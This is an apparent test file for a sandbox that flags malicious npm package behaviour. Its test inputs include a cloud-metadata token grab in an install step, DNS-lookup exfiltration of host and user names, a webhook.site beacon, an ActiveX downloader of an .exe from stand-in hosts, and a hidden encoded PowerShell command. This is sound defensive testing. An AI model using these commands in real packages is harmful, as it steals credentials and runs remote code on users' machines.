import assert from "node:assert/strict";
import test from "node:test";
import { runInFakePc } from "../sandbox/run.js";

const encode = (text) => new TextEncoder().encode(text);
const about = [{ name: "package.json", bytes: encode('{"name":"example","version":"1.0.0","main":"index.js"}') }];
const verdict = async (name, code, options = {}) => (await runInFakePc(name, encode(code), options)).verdict;
const start = (command) => `require("child_process").execSync(${JSON.stringify(command)});`;

test("an install step that asks the cloud service for access keys is dangerous", async () => {
  const command = "curl -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token";
  assert.equal(await verdict("install.js", start(command), { files: about, purpose: "install" }), "danger");
});

test("a package that sends the name of the PC in a name lookup is noticed", async () => {
  const code = 'const os = require("os"); require("child_process").exec(`nslookup ${os.hostname()}.${os.userInfo().username}.example.invalid`);';
  assert.notEqual(await verdict("index.js", code, { files: about }), "nothing");
});

test("a package that asks who you are is suspicious, npm whoami is not", async () => {
  assert.equal(await verdict("index.js", start("whoami"), { files: about }), "suspicious");
  assert.equal(await verdict("index.js", start("npm whoami"), { files: about }), "nothing");
});

test("a package that reports to a request catcher is suspicious", async () => {
  const code = 'require("https").get("https://webhook.site/11111111-2222-3333-4444-555555555555");';
  assert.equal(await verdict("index.js", code, { files: about }), "suspicious");
});

test("ordinary build steps and lookups stay quiet", async () => {
  assert.equal(await verdict("install.js", start("node-gyp rebuild"), { files: about, purpose: "install" }), "nothing");
  assert.equal(await verdict("index.js", start("ping example.com"), { files: about }), "nothing");
  assert.equal(await verdict("index.js", start("curl -o C:\\Users\\demo\\Downloads\\a.zip https://example.com/a.zip"), { files: about }), "nothing");
});

test("a script that tries one program on two servers is suspicious", async () => {
  const get = (host) => `try { var x = new ActiveXObject("MSXML2.XMLHTTP"); x.open("GET", "http://${host}/69.exe", false); x.send(); } catch (e) {}\n`;
  assert.notEqual(await verdict("invoice.js", get("one.example.invalid") + get("two.example.invalid")), "nothing");
});

test("a PowerShell file that holds a whole command line is run", async () => {
  const hidden = Buffer.from('Set-Content -Path "$env:TEMP\\note.txt" -Value "hello"', "utf16le").toString("base64");
  const result = await runInFakePc("a.ps1", encode(`"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" -exec bypass -NonInteractive -windowstyle hidden -e ${hidden}`));
  assert.equal(result.error || "", "");
  assert.ok(result.events.some((event) => event.kind === "write"), JSON.stringify(result.events));
});
